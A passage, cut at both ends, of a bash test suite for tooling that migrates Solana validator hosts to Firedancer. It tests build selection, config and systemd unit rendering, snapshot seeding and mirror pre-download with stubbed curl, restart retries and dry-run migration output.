  assert_eq "$(fd_pick_asset AuthenticAMD 26 "avx2 avx512f")" "firedancer-linux-amd64-zen5"

  it "picks the zen4 build for AMD family 25 with AVX-512"
  assert_eq "$(fd_pick_asset AuthenticAMD 25 "avx2 avx512f")" "firedancer-linux-amd64-zen4"

  it "picks the generic build for Zen 3 (family 25, no AVX-512)"
  assert_eq "$(fd_pick_asset AuthenticAMD 25 "avx2")" "firedancer-linux-amd64"

  it "picks the generic build for Intel even with AVX-512"
  assert_eq "$(fd_pick_asset GenuineIntel 6 "avx2 avx512f")" "firedancer-linux-amd64"

  it "picks nothing for a CPU without AVX2"
  fd_pick_asset GenuineIntel 6 "sse4_2" >/dev/null; rc=$?
  assert_eq "$rc" "1"

  it "compares glibc versions numerically"
  fd_version_ge 2.39 2.38; a=$?; fd_version_ge 2.4 2.38; b=$?
  assert_eq "$a$b" "01"

  tables="$(cat "$ROOT/test/fixtures/concorde-tables.toml")"
  out="$(fd_render_concorde_tables "$tables" /home/sol/firedancer/arb-signer.json JUP OKX)"

  it "sets the signer path in the Concorde tables"
  assert_contains "$out" 'signer_key_path = "/home/sol/firedancer/arb-signer.json"'

  it "sets the token ledgers in the Concorde tables"
  assert_contains "$out" 'okx_token_ledger = "OKX"'

  it "leaves every other Concorde key at the build default"
  assert_eq "$(diff <(echo "$tables") <(echo "$out") | grep -c '^>')" "3"

  out="$(fd_render_unit /home/sol/firedancer/firedancer /home/sol/firedancer/config.toml sol)"

  it "the unit can never run alongside the Agave unit"
  assert_contains "$out" "Conflicts=sol.service"

  it "the unit re-runs configure before each start"
  assert_contains "$out" "ExecStartPre=/home/sol/firedancer/firedancer configure init all --config /home/sol/firedancer/config.toml"

  # A real keypair layout: 32 secret bytes, then the 32 public ones
  key_dir="$(mktemp -d)"
  python3 -c 'import json,sys; json.dump([7]*32+[0]+list(range(1,32)), open(sys.argv[1],"w"))' "${key_dir}/unstaked.json"
  ln -s "${key_dir}/unstaked.json" "${key_dir}/identity.json"
  key_info="$(bash -c "$(fd_key_info_cmd "${key_dir}/identity.json")")"
  real_target="$(cd "$key_dir" && pwd -P)/unstaked.json"

  it "works out a keypair's pubkey on the host, leading zero byte included"
  assert_eq "$(cut -d'|' -f3 <<<"$key_info")" "1thX6LZfHDZZKUs92febYZhYRcXddmzfzF2NvTkPNE"

  it "shows which file an identity symlink points at, with its pubkey"
  assert_eq "$(fd_key_label "$key_info" "${key_dir}/identity.json")" \
    "${key_dir}/identity.json -> ${real_target}  1thX6LZfHDZZKUs92febYZhYRcXddmzfzF2NvTkPNE"

  it "falls back to the bare path when the host told us nothing"
  assert_eq "$(fd_key_label "" "/home/sol/identity.json")" "/home/sol/identity.json"
  rm -rf "$key_dir"

  it "names the group when handing files to a user, not the bare 'user:' form"
  assert_eq "$(fd_chown_cmd sol)" 'chown sol:$(id -gn sol)'

  # Run the generated install lines against a scratch file
  rot_dir="$(mktemp -d)"
  # shellcheck disable=SC2034  # read by the eval'd lines
  ( FD_LOGROTATE_FILE="${rot_dir}/firedancer"; eval "$(fd_render_logrotate_install /mnt/ledger/firedancer/firedancer.log)" ) >/dev/null

  it "installs rotation for the Firedancer log, by copy because the file stays open"
  assert_contains "$(cat "${rot_dir}/firedancer")" "/mnt/ledger/firedancer/firedancer.log {"
  assert_contains "$(cat "${rot_dir}/firedancer")" "copytruncate"
  rm -rf "$rot_dir"

  nr_dir="$(mktemp -d)"
  # shellcheck disable=SC2034  # read by the eval'd lines
  ( NEEDRESTART_FILE="${nr_dir}/conf.d/90-validator.conf"; eval "$(render_needrestart_exclude sol)" ) >/dev/null

  it "tells needrestart never to restart the validator after a package upgrade, whichever client runs"
  assert_eq "$(grep -v '^#' "${nr_dir}/conf.d/90-validator.conf")" '$nrconf{override_rc}{qr(^(sol|firedancer)\.service$)} = 0;'

  it "and covers an Agave unit that goes by another name"
  assert_contains "$(render_needrestart_exclude agave-validator)" 'qr(^(sol|firedancer|agave-validator)\.service$)'
  rm -rf "$nr_dir"

  # Run the generated seeding lines against scratch directories
  seed_dir="$(mktemp -d)"; mkdir "$seed_dir/agave" "$seed_dir/fd"
  touch "$seed_dir/agave/snapshot-100-OLDhash.tar.zst" "$seed_dir/agave/incremental-snapshot-100-190-OLDinc.tar.zst" \
        "$seed_dir/agave/snapshot-200-NEWhash.tar.zst" "$seed_dir/agave/incremental-snapshot-200-250-INCa.tar.zst" \
        "$seed_dir/agave/incremental-snapshot-200-1050-INCb.tar.zst"
  seed_out="$(eval "$(fd_render_snapshot_seed "$seed_dir/agave" "$seed_dir/fd" "$(id -un)")")"

  it "seeds Firedancer with Agave's newest full snapshot and the newest incremental on it"
  assert_eq "$(ls "$seed_dir/fd" | paste -sd, -)" "incremental-snapshot-200-1050-INCb.tar.zst,snapshot-200-NEWhash.tar.zst"

  it "links the snapshot rather than copying 100+ GB when the owner already matches"
  assert_contains "$seed_out" "seeded snapshot-200-NEWhash.tar.zst (linked from"

  it "leaves Agave's own snapshots where they were"
  assert_eq "$(ls "$seed_dir/agave" | wc -l | tr -d ' ')" "5"

  it "does not seed when Firedancer already holds a full snapshot at least as new"
  assert_contains "$(eval "$(fd_render_snapshot_seed "$seed_dir/agave" "$seed_dir/fd" "$(id -un)")")" "already holds a full snapshot at slot 200"

  it "says so when Agave has no snapshot to hand over"
  assert_contains "$(eval "$(fd_render_snapshot_seed "$seed_dir/none" "$seed_dir/fd" "$(id -un)")")" "no Agave snapshot in"
  rm -rf "$seed_dir"

  # Run the generated pre-download lines with curl replaced by a mirror and a
  # trusted validator that live in scratch files. The mirror's file is a little
  # over 3 MiB and is fetched in 1 MiB pieces, so there are four of them.
  pf_dir="$(mktemp -d)"; mkdir "$pf_dir/fd" "$pf_dir/agave"
  pf_key="7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2"
  pf_name="snapshot-300-HD9P3x1tKAqbNvn8PJzNrqmJA9nBxNHCompRkfGT8Edm.tar.zst"
  { printf '\x28\xb5\x2f\xfd'; head -c 3146727 /dev/urandom; } > "$pf_dir/mirror-file"
  pf_size=3146731
  printf '[snapshots.sources.gossip]\n    allow_list = [\n        "%s",\n    ]\n' "$pf_key" > "$pf_dir/config.toml"
  printf 'NOTICE snapct: allowed gossip peer added with public key `%s` and RPC address `10.0.0.9:8899`\n' "$pf_key" > "$pf_dir/fd.log"
  # prefetch <agave dir or ""> [rpc port] — knobs, all optional:
  #   PEER_NAME    the full snapshot the trusted validator serves
  #   SHORT_BY     every piece comes up this many bytes short, every time
  #   FLAKY=1      each piece comes up short the first time it is asked for
  #   MIRROR_NAME  what the mirror serves (default: $pf_name)
  #   MOVES_ON=1   the mirror serves another snapshot once the download has begun
  #   MIRRORS      the mirrors asked (default: https://mirror.test)
  #   MIRROR_DOWN=1  https://mirror.test does not answer
  #   SECOND_NAME  what https://second.test serves; it does not answer without this
  #   SHA          the SHA-256 https://mirror.test publishes for $pf_name in latest.json
  prefetch() {
    (
      rm -f "$pf_dir"/asked.* "$pf_dir/started"
      curl() {
        local out="" range="" url="" headers=false post=false s e short
        while (($#)); do
          case "$1" in
            -o) out="$2"; shift 2 ;;
            -r) range="$2"; shift 2 ;;
            -D) headers=true; shift 2 ;;
            -X) post=true; shift 2 ;;
            -m|-A|-H|-d|-w|--connect-timeout|--speed-limit|--speed-time) shift 2 ;;
            -*) shift ;;
            *)  url="$1"; shift ;;
          esac
        done
        case "$url" in
          http://10.0.0.9:8899/snapshot.tar.bz2) printf '%s' "http://10.0.0.9:8899/${PEER_NAME}" ;;
          https://mirror.test/latest.json)
            [ -z "${SHA:-}" ] || printf '{"cluster":"mainnet-beta","full":{"name":"%s","sha256":"%s"}}' "$pf_name" "$SHA" ;;
          https://second.test/snapshot.tar.bz2)
            [ -z "${SECOND_NAME:-}" ] || printf '%s' "https://store.test/${SECOND_NAME}?sig=1" ;;
          https://mirror.test/snapshot.tar.bz2)
            if [ -n "${MIRROR_DOWN:-}" ]; then
              :
            elif [ -n "${MOVES_ON:-}" ] && [ -e "$pf_dir/started" ]; then
              printf '%s' "https://store.test/snapshot-999-HD9P3x1tKAqbNvn8PJzNrqmJA9nBxNHCompRkfGT8Edm.tar.zst?sig=2"
            else
              printf '%s' "https://store.test/${MIRROR_NAME:-$pf_name}?sig=1"
            fi ;;
          https://api.mainnet-beta.solana.com)
            $post && printf '{"result":[{"pubkey":"%s","rpc":"10.0.0.9:8899"},{"pubkey":"SomeoneElse","rpc":"10.9.9.9:8899"}]}' "$pf_key" ;;
          https://store.test/*)
            if $headers; then
              printf 'HTTP/1.1 206 Partial Content\r\nContent-Range: bytes 0-0/%s\r\n' "$pf_size"
            else
              : > "$pf_dir/started"
              s="${range%-*}"; e="${range#*-}"; short="${SHORT_BY:-0}"
              if [ -n "${FLAKY:-}" ] && [ ! -e "$pf_dir/asked.$s" ]; then short=7; fi
              : > "$pf_dir/asked.$s"
              tail -c "+$((s + 1))" "$pf_dir/mirror-file" 2>/dev/null | head -c "$((e - s + 1 - short))"
            fi ;;
        esac
      }
      # shellcheck disable=SC2034  # read by the eval'd lines
      PF_PROGRESS_SECONDS=0.1 PF_RETRY_SECONDS=0 PF_CHUNK_MB=1 PF_STREAMS=3
      eval "$(fd_render_snapshot_prefetch "${MIRRORS:-https://mirror.test}" "$pf_dir/fd" "$(id -un)" "$pf_dir/config.toml" "$pf_dir/fd.log" "$1" "${2:-8899}")"
    )
  }
  prefetch_down() { ( curl() { return 7; }; eval "$(fd_render_snapshot_prefetch https://mirror.test "$pf_dir/fd" "$(id -un)" "$pf_dir/config.toml" "$pf_dir/fd.log" "" none)" ); }
  pf_left="agave,config.toml,fd,fd.log,mirror-file"
  pf_tidy() { rm -f "$pf_dir"/asked.* "$pf_dir/started"; ls -A "$pf_dir" | paste -sd, -; }

  it "does not take the mirror's snapshot when no trusted validator serves the same one"
  assert_contains "$(PEER_NAME="snapshot-200-SomeOtherHashSomeOtherHashSomeOtherHash1.tar.zst" prefetch "")" "no trusted validator serves ${pf_name}"

  it "and leaves the snapshot directory empty then"
  assert_eq "$(ls -A "$pf_dir/fd" | wc -l | tr -d ' ')" "0"

  it "discards a download whose pieces keep coming up short"
  assert_contains "$(PEER_NAME="$pf_name" SHORT_BY=1 prefetch "")" "did not complete — discarded"

  it "and leaves nothing behind from it"
  assert_eq "$(pf_tidy)" "$pf_left"
  assert_eq "$(ls -A "$pf_dir/fd" | wc -l | tr -d ' ')" "0"

  it "discards the download when the mirror moves on to another snapshot part way"
  assert_contains "$(PEER_NAME="$pf_name" FLAKY=1 MOVES_ON=1 prefetch "")" "did not complete — discarded"
  assert_eq "$(pf_tidy)" "$pf_left"

  it "gives up at the deadline and lets Firedancer start"
  assert_contains "$(PEER_NAME="$pf_name" PF_DEADLINE=0 prefetch "")" "did not complete — discarded"
  assert_eq "$(pf_tidy)" "$pf_left"

  touch "$pf_dir/agave/snapshot-300-AgaveOwnCopyAgaveOwnCopyAgaveOwnCopy1.tar.zst"
  it "skips the download when Agave holds that full snapshot already"
  assert_contains "$(PEER_NAME="$pf_name" prefetch "$pf_dir/agave")" "Agave already holds the full snapshot at slot 300"

  # Two older full snapshots and their incrementals are on disk before the fetch
  for old_slot in 100 200; do
    : > "$pf_dir/fd/snapshot-${old_slot}-OldFuLLoLdFuLLoLdFuLLoLdFuLLoLdFuLL${old_slot}.tar.zst"
    : > "$pf_dir/fd/incremental-snapshot-${old_slot}-$((old_slot + 50))-oLdincoLdincoLdincoLdincoLdincoLd${old_slot}.tar.zst"
  done
  pf_out="$(PEER_NAME="$pf_name" FLAKY=1 prefetch "")"
  it "fetches the mirror's full snapshot when a trusted validator serves the same slot and hash"
  assert_contains "$pf_out" "1 of 1 trusted validators serve ${pf_name}"
  assert_contains "$pf_out" "in 4 pieces, 3 at a time"

  it "a piece that comes up short is fetched again, and the file is the mirror's byte for byte"
  assert_eq "$(cmp "$pf_dir/mirror-file" "$pf_dir/fd/$pf_name" && echo same)" "same"

  it "the file is the validator user's, closed to everyone else"
  assert_eq "$(find "$pf_dir/fd/$pf_name" -perm 600 -user "$(id -un)" | wc -l | tr -d ' ')" "1"

  it "cleans up its working directory"
  assert_eq "$(pf_tidy)" "$pf_left"

  it "keeps the full snapshot from before and removes older ones, with their incrementals"
  assert_eq "$(ls "$pf_dir/fd" | cut -d- -f1-3 | cut -d. -f1 | paste -sd, -)" "incremental-snapshot-200,snapshot-200-OldFuLLoLdFuLLoLdFuLLoLdFuLLoLdFuLL200,snapshot-300-HD9P3x1tKAqbNvn8PJzNrqmJA9nBxNHCompRkfGT8Edm"
  assert_contains "$pf_out" "removed snapshot-100-"

  it "fetches nothing when that full snapshot is on disk already"
  assert_contains "$(PEER_NAME="$pf_name" prefetch "")" "slot 300 is already on disk"

  rm -f "$pf_dir/fd"/*; : > "$pf_dir/fd.log"
  it "on a host that has run no validator, a public RPC endpoint names the trusted validators"
  assert_contains "$(PEER_NAME="$pf_name" prefetch "" none)" "1 of 1 trusted validators serve ${pf_name}"
  assert_eq "$(cmp "$pf_dir/mirror-file" "$pf_dir/fd/$pf_name" && echo same)" "same"

  it "a mirror that names something other than a snapshot is passed over"
  assert_contains "$(MIRROR_NAME="index.html" PEER_NAME="$pf_name" prefetch "")" "named no snapshot — skipped"

  it "and so is one that does not answer"
  assert_contains "$(PEER_NAME="$pf_name" prefetch_down)" "did not answer — skipped"

  # The mirror publishes a SHA-256 for its file in latest.json
  pf_sha="$(sha256sum "$pf_dir/mirror-file" | cut -d' ' -f1)"
  rm -f "$pf_dir/fd"/*
  pf_out="$(PEER_NAME="$pf_name" SHA="$pf_sha" prefetch "")"
  it "the downloaded file is checked against the SHA-256 the mirror publishes"
  assert_contains "$pf_out" "the SHA-256 matches (${pf_sha})"
  assert_eq "$(cmp "$pf_dir/mirror-file" "$pf_dir/fd/$pf_name" && echo same)" "same"

  rm -f "$pf_dir/fd"/*
  pf_out="$(PEER_NAME="$pf_name" SHA="$(printf '%064d' 0)" prefetch "")"
  it "a file that does not match it is discarded"
  assert_contains "$pf_out" "does not match the SHA-256 https://mirror.test publishes for it — discarded"
  assert_eq "$(ls -A "$pf_dir/fd" | wc -l | tr -d ' ')" "0"
  assert_eq "$(pf_tidy)" "$pf_left"

  it "a published SHA-256 that is not one is not used"
  pf_out="$(PEER_NAME="$pf_name" SHA="not-a-checksum" prefetch "")"
  assert_contains "$pf_out" "https://mirror.test publishes no SHA-256 for it — the bytes are not checked"

  it "and a mirror that publishes none says the bytes are not checked"
  rm -f "$pf_dir/fd"/*
  assert_contains "$(PEER_NAME="$pf_name" prefetch "")" "https://mirror.test publishes no SHA-256 for it — the bytes are not checked"

  # Two mirrors
  pf_two="https://mirror.test,https://second.test"
  pf_old="snapshot-200-oLdoLdoLdoLdoLdoLdoLdoLdoLdoLdoLdoLd.tar.zst"
  rm -f "$pf_dir/fd"/*
  pf_out="$(MIRRORS="$pf_two" MIRROR_DOWN=1 SECOND_NAME="$pf_name" PEER_NAME="$pf_name" prefetch "")"
  it "when the first mirror does not answer, the snapshot comes from the second"
  assert_contains "$pf_out" "https://mirror.test did not answer — skipped"
  assert_contains "$pf_out" "from https://second.test in 4 pieces"
  assert_eq "$(cmp "$pf_dir/mirror-file" "$pf_dir/fd/$pf_name" && echo same)" "same"

  rm -f "$pf_dir/fd"/*
  pf_out="$(MIRRORS="$pf_two" SECOND_NAME="$pf_name" PEER_NAME="$pf_name" prefetch "")"
  it "when both serve the same snapshot, the first one named is used"
  assert_contains "$pf_out" "from https://mirror.test in 4 pieces"
  assert_not_contains "$pf_out" "second.test"

  rm -f "$pf_dir/fd"/*
  pf_out="$(MIRRORS="$pf_two" MIRROR_NAME="$pf_old" SECOND_NAME="$pf_name" PEER_NAME="$pf_name" prefetch "")"
  it "a first mirror that is a snapshot behind does not stand in the way of a current one"
  assert_contains "$pf_out" "from https://second.test in 4 pieces"
  assert_eq "$(ls "$pf_dir/fd")" "$pf_name"

  rm -f "$pf_dir/fd"/*
  pf_out="$(MIRRORS="$pf_two" SECOND_NAME="snapshot-999-HD9P3x1tKAqbNvn8PJzNrqmJA9nBxNHCompRkfGT8Edm.tar.zst" PEER_NAME="$pf_name" prefetch "")"
  it "a mirror naming a snapshot no trusted validator serves is passed over for one that is vouched for"
  assert_contains "$pf_out" "no trusted validator serves snapshot-999-HD9P3x1tKAqbNvn8PJzNrqmJA9nBxNHCompRkfGT8Edm.tar.zst (1 answered) — not taking it from https://second.test"
  assert_contains "$pf_out" "from https://mirror.test in 4 pieces"
  assert_eq "$(ls "$pf_dir/fd")" "$pf_name"

  rm -f "$pf_dir/fd"/*
  pf_out="$(MIRRORS="$pf_two" SHORT_BY=1 SECOND_NAME="$pf_name" PEER_NAME="$pf_name" prefetch "")"
  it "when the download fails from every mirror, the last line says none delivered"
  assert_contains "$pf_out" "the download from https://mirror.test did not complete — discarded"
  assert_contains "$pf_out" "the download from https://second.test did not complete — discarded"
  assert_eq "$(tail -1 <<<"$pf_out")" "snapshot pre-download: none of the 2 mirrors gave a current snapshot — Firedancer downloads from its peers"
  assert_eq "$(ls -A "$pf_dir/fd" | wc -l | tr -d ' ')" "0"
  assert_eq "$(pf_tidy)" "$pf_left"

  : > "$pf_dir/fd/$pf_old"
  pf_out="$(MIRRORS="$pf_two" MIRROR_NAME="$pf_old" SHORT_BY=1 SECOND_NAME="$pf_name" PEER_NAME="$pf_name" prefetch "")"
  it "an older snapshot on disk is not called current when the newer one could not be fetched"
  assert_not_contains "$pf_out" "already on disk"
  assert_contains "$pf_out" "none of the 2 mirrors gave a current snapshot"
  rm -f "$pf_dir/fd"/*

  # The same lines, installed as the script the unit runs before each start
  pf_script="$pf_dir/prefetch-script"
  ( FD_PREFETCH_SCRIPT="$pf_script"; chown() { :; }
    eval "$(fd_render_prefetch_install on https://mirror.test /mnt/ledger/firedancer/snapshots sol /home/sol/firedancer/config.toml /mnt/ledger/firedancer/firedancer.log)" ) >/dev/null
  it "the pre-start script is a whole bash script that parses"
  assert_eq "$(head -1 "$pf_script")" "#!/bin/bash"
  assert_eq "$(bash -n "$pf_script" && echo parses)" "parses"

  it "it carries this host's mirror, directories and user, and asks no local Agave"
  assert_contains "$(cat "$pf_script")" 'PF_MIRROR="https://mirror.test"'
  assert_contains "$(cat "$pf_script")" 'PF_TO="/mnt/ledger/firedancer/snapshots"'
  assert_contains "$(cat "$pf_script")" 'PF_RPC_PORT="none"'
  assert_contains "$(cat "$pf_script")" 'PF_AGAVE=""'

  it "it can never fail the start: it ends with exit 0 and is executable"
  assert_eq "$(tail -1 "$pf_script")" "exit 0"
  assert_eq "$(test -x "$pf_script" && echo yes)" "yes"

  ( FD_PREFETCH_SCRIPT="$pf_script"; eval "$(fd_render_prefetch_install off)" )
  it "turned off, the script is taken away"
  assert_file_missing "$pf_script"
  rm -rf "$pf_dir"

  # The wait for a window, run for real with a short command in place of "firedancer wait"
  fd_wait() {
    ( set -e; eval "$(fd_render_wait "$1")"; echo "went on" ) 2>&1
    echo "--- rc=$?"
  }
  fdw_out="$(FD_WAIT_SAY_SECONDS=1 fd_wait "sleep 2")"
  it "a wait for a window says it is still waiting, so a silent terminal is not taken for a hang"
  assert_contains "$fdw_out" "still waiting for a window, 0 min so far. Nothing has been stopped"

  it "and what follows the wait runs once it has a window"
  assert_order "$fdw_out" "Found a window after 0 min" "went on"
  assert_contains "$fdw_out" "--- rc=0"

  fdw_out="$(fd_wait "exit 3")"
  it "a wait that finds no window stops there with its own exit status"
  assert_not_contains "$fdw_out" "went on"
  assert_not_contains "$fdw_out" "Found a window"
  assert_contains "$fdw_out" "--- rc=3"

  # The restart, run with systemctl replaced: START_FAILS is how many starts fail first
  fd_restart() {
    (
      calls="$(mktemp)"
      systemctl() {
        echo "$*" >> "$calls"
        case "$1" in
          show)  echo "" ;;
          start) [ "$(grep -c '^start' "$calls")" -gt "${START_FAILS:-0}" ] ;;
        esac
      }
      journalctl() { echo "journal lines"; }
      sleep() { echo "sleep $*" >> "$calls"; }
      ( eval "$(fd_render_restart "the way back")" ); rc=$?
      echo "--- rc=$rc"; cat "$calls"; rm -f "$calls"
    )
  }
  fdr_out="$(fd_restart)"
  it "an upgrade stops Firedancer and only then starts it, never a plain restart"
  assert_order "$fdr_out" "stop firedancer" "start firedancer"
  assert_not_contains "$fdr_out" "restart firedancer"
  assert_contains "$fdr_out" "firedancer.service restarted"
  assert_contains "$fdr_out" "--- rc=0"

  fdr_out="$(START_FAILS=2 fd_restart)"
  it "a start that fails is tried again, and the upgrade goes on once one works"
  assert_contains "$fdr_out" "did not start (attempt 2 of 4) — trying again"
  assert_contains "$fdr_out" "firedancer.service restarted"
  assert_contains "$fdr_out" "--- rc=0"
  assert_eq "$(grep -c '^start firedancer' <<<"$fdr_out")" "3"

  fdr_out="$(START_FAILS=9 fd_restart)"
  it "after four failed starts it stops, shows the journal and the way back"
  assert_eq "$(grep -c '^start firedancer' <<<"$fdr_out")" "4"
  assert_contains "$fdr_out" "firedancer.service failed to start:"
  assert_contains "$fdr_out" "journal lines"
  assert_contains "$fdr_out" "the way back"
  assert_contains "$fdr_out" "--- rc=1"
  assert_not_contains "$fdr_out" "firedancer.service restarted"

  it "the unit runs the pre-download after configure, lets it fail, and waits long enough for it"
  unit_on="$(fd_render_unit /fd/firedancer /fd/config.toml sol on)"
  assert_order "$unit_on" "ExecStartPre=/fd/firedancer configure init all" "ExecStartPre=-${FD_PREFETCH_SCRIPT}"
  assert_order "$unit_on" "ExecStartPre=-${FD_PREFETCH_SCRIPT}" "ExecStart=/fd/firedancer run"
  assert_contains "$unit_on" "TimeoutStartSec=$((FD_SNAPSHOT_DEADLINE * 2))"

  it "without it the unit has neither line"
  assert_not_contains "$(fd_render_unit /fd/firedancer /fd/config.toml sol off)" "snapshot-prefetch"
  assert_not_contains "$(fd_render_unit /fd/firedancer /fd/config.toml sol)" "TimeoutStartSec"

  it "the unit asks for the open-file limit the sysctl step provides"
  assert_contains "$out" "LimitNOFILE=${FD_NOFILE}"

  # Run the generated root lines against a fake sysctl that records what it is given
  nofile_dir="$(mktemp -d)"
  run_nofile_step() {
    ( sysctl() { if [[ "$1" == "-n" ]]; then echo "$1_current"; else echo "$*" >> "${nofile_dir}/calls"; fi; }
      # shellcheck disable=SC2034  # read by the eval'd lines
      FD_SYSCTL_FILE="${nofile_dir}/90-firedancer.conf"
      eval "$(fd_render_nofile_sysctl | sed "s/\\\$(sysctl -n fs.nr_open)/$1/")" )
  }

  it "raises fs.nr_open when the host's value is below the unit's limit"
  run_nofile_step 1000000 >/dev/null
  assert_eq "$(cat "${nofile_dir}/90-firedancer.conf")" "fs.nr_open = ${FD_NOFILE}"
  assert_contains "$(cat "${nofile_dir}/calls")" "fs.nr_open=${FD_NOFILE}"

  it "leaves fs.nr_open alone when it is already large enough"
  rm -f "${nofile_dir}/90-firedancer.conf" "${nofile_dir}/calls"
  run_nofile_step 1048576 >/dev/null
  assert_eq "$(ls "$nofile_dir" | wc -l | tr -d ' ')" "0"
  rm -rf "$nofile_dir"
fi

# === Firedancer: reawaken.sh ==================================================
if should_run "reawaken"; then
group "reawaken.sh"
  source "${ROOT}/lib/hexis.sh"
  source "${ROOT}/lib/firedancer.sh"
  source "${ROOT}/lib/remote.sh"
  reawaken() { ( cd "$ROOT" && ./reawaken.sh "$@" ) 2>&1; }
  T="$ROOT/test/fixtures/concorde-tables.toml"

  base_args=(stage --host 1.2.3.4 --ssh-key "$WORK/key" --concorde-tables "$T" --dry-run)

  # --- Hexis Agave source ---
  fd_host "$WORK/fd-hexis.responses" "" "${KV}${JITO}${HEXIS}"
  out="$(STUB_RESPONSES=$WORK/fd-hexis.responses reawaken "${base_args[@]}")"

  it "recognises a Hexis Agave host"
  assert_contains "$out" "Hexis Agave -> Firedancer with the Concorde"

  it "picks the build from the host CPU"
  assert_contains "$out" "Build: firedancer-linux-amd64-zen4"

  it "carries the identity over"
  assert_contains "$out" 'identity_key = "/home/sol/identity.json"'

  it "carries a separate authorized voter over"
  assert_contains "$out" '"/home/sol/staked_identity.json",'

  it "carries the vote account over"
  assert_contains "$out" 'vote_account = "VoTe111"'

  it "turns Alpenglow on"
  assert_contains "$out" "alpenglow = true"

  it "keeps telemetry on for the SFDP"
  assert_contains "$out" "telemetry = true"

  it "carries the Block Engine over"
  assert_contains "$out" 'url = "https://ny.mainnet.block-engine.jito.wtf"'

  it "carries the tip commission over"
  assert_contains "$out" "commission_bps = 1000"

  it "carries the merkle root upload authority over as the tip distribution authority"
  assert_contains "$out" 'tip_distribution_authority = "AUTH111"'

  it "flags a carried-over tip authority that differs from the Hexis docs"
  assert_contains "$out" "The Hexis Firedancer docs use $FD_TIP_DISTRIBUTION_AUTHORITY"

  it "defaults the tip programs the source does not name"
  assert_contains "$out" 'tip_payment_program_addr = "T1pyyaTNZsKv2WcRAB8oVnk93mLJw2XzjtVYqCsaHqt"'

  it "sends shred receivers to the leader list"
  assert_contains "$out" "additional_shred_destinations_leader = ["

  it "never uses the retransmit list"
  assert_not_contains "$out" "additional_shred_destinations_retransmit"

  it "uses simple RSS queues when DoubleZero is a receiver"
  assert_contains "$out" 'rss_queue_mode = "simple"'

  it "limits snapshots to three or more known validators"
  assert_contains "$out" "allow_any = false"

  it "reuses the Hexis Agave signer"
  assert_contains "$out" "/home/sol/hexis/arb_signer_keypair.json (the Hexis Agave signer)"

  it "points the Concorde at the root-owned copy of the signer"
  assert_contains "$out" 'signer_key_path = "/home/sol/firedancer/arb-signer.json"'

  it "carries the token ledgers from arb-config.toml"
  assert_contains "$out" 'jupiter_token_ledger = "JUPfromAgave"'

  it "binds metrics to the host address"
  assert_contains "$out" 'prometheus_listen_address = "9.9.9.9"'

  it "puts Firedancer's data beside, not inside, Agave's snapshots"
  assert_contains "$out" 'snapshots = "/mnt/ledger/firedancer/snapshots"'

  it "leaves RPC off and says what that breaks"
  assert_contains "$out" "RPC:            off"

  it "a dry run changes nothing"
  assert_contains "$out" "nothing was changed on sol@1.2.3.4"

  it "a dry run never asks for sudo"
  assert_not_contains "$out" "Sudo password"

  out="$(STUB_RESPONSES=$WORK/fd-hexis.responses reawaken "${base_args[@]}" --enable-rpc --snapshot-allow-any)"

  it "--enable-rpc turns the RPC tile on"
  assert_contains "$out" "[tiles.rpc]"

  it "--snapshot-allow-any drops the allow list"
  assert_not_contains "$out" "allow_any = false"

  # --- Jito source ---
  fd_host "$WORK/fd-jito.responses" "" "${KV}${JITO}"
  out="$(STUB_RESPONSES=$WORK/fd-jito.responses reawaken "${base_args[@]}")"

  it "recognises a Jito host"
  assert_contains "$out" "Startup script: Jito"

  it "a Jito host has no arb signer to reuse, and says so"
  assert_contains "$out" "No arb signer: Jito has none to reuse"

  out="$(STUB_RESPONSES=$WORK/fd-jito.responses reawaken "${base_args[@]}" --hexis-signer "$WORK/signer.json")"

  it "a Jito host migrates with --hexis-signer"
  assert_contains "$out" "Jito -> Firedancer with the Concorde"

  it "the Hexis-issued signer brings the Hexis token ledgers"
  assert_contains "$out" 'okx_token_ledger = "FZ2tnmpsGG2JxruyAPRrSBFARGAQtcVvTmt8z83kM5yC"'

  out="$(STUB_RESPONSES=$WORK/fd-jito.responses reawaken "${base_args[@]}" --generate-signer)"

  it "a generated signer gets no token ledgers"
  assert_contains "$out" 'okx_token_ledger = ""'

  it "a generated signer comes with the flash-loan warning"
  assert_contains "$out" "flash loans off until Hexis has its MarginFi account"

  # --- plain Agave source ---
  fd_host "$WORK/fd-agave.responses" "" "    --known-validator K1 ${L}"
  out="$(STUB_RESPONSES=$WORK/fd-agave.responses reawaken "${base_args[@]}" --hexis-signer "$WORK/signer.json")"

  it "recognises a plain Agave host"
  assert_contains "$out" "Startup script: plain Agave"

  it "plain Agave needs a Block Engine decision"
  assert_contains "$out" "has no --block-engine-url"

  out="$(STUB_RESPONSES=$WORK/fd-agave.responses reawaken "${base_args[@]}" --hexis-signer "$WORK/signer.json" \
        --block-engine-url https://frankfurt.mainnet.block-engine.jito.wtf)"

  it "plain Agave with a Block Engine still needs a commission"
  assert_contains "$out" "pass --commission-bps"

  out="$(STUB_RESPONSES=$WORK/fd-agave.responses reawaken "${base_args[@]}" --hexis-signer "$WORK/signer.json" \
        --block-engine-url https://frankfurt.mainnet.block-engine.jito.wtf --commission-bps 800)"

  it "plain Agave migrates once the Block Engine is given"
  assert_contains "$out" 'url = "https://frankfurt.mainnet.block-engine.jito.wtf"'

  it "plain Agave gets the Jito mainnet tip distribution authority"
  assert_contains "$out" "tip_distribution_authority = \"$FD_TIP_DISTRIBUTION_AUTHORITY\""

  it "fewer than three known validators falls back to any gossip peer"
  assert_contains "$out" "Snapshots from: any gossip peer"

  out="$(STUB_RESPONSES=$WORK/fd-agave.responses reawaken "${base_args[@]}" --hexis-signer "$WORK/signer.json" --no-block-engine)"

  it "--no-block-engine leaves the bundle tile out"
  assert_not_contains "$out" "[tiles.bundle]"

  it "--no-block-engine is called out in the plan"
  assert_contains "$out" "Block Engine:   OFF"

  # --- refusals ---
  fd_host "$WORK/fd-placeholder.responses" "" "${KV}    --block-engine-url <FILL_IN_BLOCK_ENGINE_URL> ${L}    --commission-bps 0 ${L}${HEXIS}"
  it "refuses a validator.sh that still has an arise.sh placeholder"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-placeholder.responses reawaken "${base_args[@]}")" "still has a placeholder for --block-engine-url"

  fd_host "$WORK/fd-noavx.responses" "flags=" "${KV}${JITO}${HEXIS}"
  it "refuses a CPU without AVX2"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-noavx.responses reawaken "${base_args[@]}")" "has no AVX2"

  fd_host "$WORK/fd-glibc.responses" "glibc=2.35" "${KV}${JITO}${HEXIS}"
  it "refuses a glibc older than the build needs"
